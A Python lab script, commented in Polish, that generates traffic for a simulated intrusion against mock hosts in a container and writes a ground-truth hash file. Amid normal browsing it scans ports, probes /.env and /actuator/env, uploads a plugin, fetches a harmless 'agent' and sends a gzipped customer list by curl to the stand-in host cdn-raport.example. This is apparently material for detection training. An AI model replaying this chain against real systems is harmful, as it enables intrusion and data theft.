"""Scenariusz 28/09 (w kontenerze): od ujawnionego /actuator/env do wysłania danych. Wszystkie kroki to zwykłe żądania do własnych atrap."""
import gzip
import hashlib
import io
import json
import os
import pathlib
import random
import threading
import time
import zipfile

from siec import Firma, sh, w_tle

R = random.Random(2809)
T = pathlib.Path("/tmp")
(T / "agent.bin").write_bytes(b"\x7fELF" + b"NIESZKODLIWY PLIK LABU " * 1500)
b = io.BytesIO()
with zipfile.ZipFile(b, "w") as z:
    z.writestr(zipfile.ZipInfo("plugin.txt", (2026, 11, 1, 0, 0, 0)), "nieszkodliwa wtyczka labu\n" * 200)
(T / "wtyczka.jar").write_bytes(b.getvalue())
csv = "id;imie;email\n" + "".join(f"{i};Klient{i};klient{i}@przyklad.example\n" for i in range(1, 2401))
(T / "klienci.csv").write_text(csv)
(T / "d.gz").write_bytes(gzip.compress(csv.encode(), mtime=0))
F = Firma({"lap-ola": "02:28:00:00:09:01", "lap-jan": "02:28:00:00:09:02", "srv-www": "02:28:00:00:09:03", "srv-db": "02:28:00:00:09:04"}, ["192.0.2.10", "203.0.113.80", "198.51.100.66"],
          {"wiadomosci.example": "192.0.2.10", "agent.monitoring.example": "192.0.2.10", "cdn-raport.example": "198.51.100.66"})
for n, cn in (("s", "agent.monitoring.example"), ("c2", "localhost")):
    sh(f"openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes -days 365 -subj /CN={cn} -keyout /tmp/{n}.key -out /tmp/{n}.pem 2>/dev/null")
F.start()
for n, a in (("srv-www", "www"), ("srv-db", "db"), ("inet", "net")):
    F.proc.append(w_tle(n, ["python3", "/lab/uslugi.py", a], "/out/uslugi.txt"))
while not all(os.path.exists("/tmp/ok-" + a) for a in ("www", "db", "net")):
    time.sleep(.2)
T0 = time.time()
CH = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/142.0.0.0 Safari/537.36"


def do(t):
    time.sleep(max(0, T0 + t - time.time()))


def c(h, *a):
    w_tle(h, ["curl", "-s", "-o", "/dev/null", "--max-time", "20", *a]).wait()


def zwykly(h, z):
    r, t = random.Random(z), 0
    while t < 66:
        t += r.uniform(2, 6)
        do(t)
        c(h, "-A", CH, r.choice(["http://wiadomosci.example/", "http://10.28.1.103/produkty", "http://10.28.1.103/koszyk"]))


def monitoring():
    for k in range(13):
        do(1 + 5 * k)
        c("lap-ola", "-k", "-A", "Monitoring/3.1", "https://agent.monitoring.example/stan")


def atak():
    z = ["--interface", "203.0.113.80", "-A", "Mozilla/5.0"]
    W = "http://10.28.1.103"
    do(6)                                                   # skan 60 portów: pełne próby połączeń z atrap adresów
    sh("ip netns exec inet python3 -c \"\nimport socket\nfor p in list(range(1,59))+[80,8080]:\n    s=socket.socket(); s.settimeout(.2); s.bind(('203.0.113.80',0))\n    s.connect_ex(('10.28.1.103',p)); s.close()\n\"")
    do(12)
    for p in ("/.git/config", "/.env", "/admin", "/actuator", "/actuator/env"):
        c("inet", *z, W + p)
        time.sleep(.4)
    do(17)
    c("inet", *z, W + "/panel")
    c("inet", *z, "-u", "raporty:Lab-2809", W + "/panel")
    do(20)
    c("inet", *z, "-u", "raporty:Lab-2809", "-F", "plik=@/tmp/wtyczka.jar", W + "/panel/wtyczki")
    do(24)
    c("srv-www", "-A", "Java-http-client/25", "http://cdn-raport.example/p/agent.bin")

    def beacon():
        for k in range(8):
            do(27 + 5 * k + R.uniform(-.3, .3))
            c("srv-www", "-k", "-A", "Java-http-client/25", f"https://cdn-raport.example/z?n={k}")
    w = threading.Thread(target=beacon)
    w.start()
    do(38)
    sh("ip netns exec srv-www python3 -c \"\nimport socket\nfor h in range(100,131):\n    for p in (22,5432):\n        s=socket.socket(); s.settimeout(.05); s.connect_ex(('10.28.1.%d'%h,p)); s.close()\n\"")
    do(46)
    sh("ip netns exec srv-www python3 -c \"\nimport socket\ns=socket.create_connection(('10.28.1.104',5432)); s.sendall(b'SELECT * FROM klienci;\\n')\nwhile s.recv(65536): pass\n\"")
    do(54)
    c("srv-www", "-A", "Java-http-client/25", "-H", "Content-Type: application/octet-stream", "--data-binary", "@/tmp/d.gz", "http://cdn-raport.example:8080/u")
    w.join()


w = [threading.Thread(target=f, args=a) for f, a in ((zwykly, ("lap-ola", 1)), (zwykly, ("lap-jan", 2)), (monitoring, ()), (atak, ()))]
[x.start() for x in w]
[x.join() for x in w]
F.stop()
s = lambda n: hashlib.sha256((T / n).read_bytes()).hexdigest()
json.dump({"wtyczka": s("wtyczka.jar"), "agent": s("agent.bin"), "dane": s("d.gz"), "klienci": s("klienci.csv"), "wierszy": 2400}, open("/out/prawda.json", "w"))
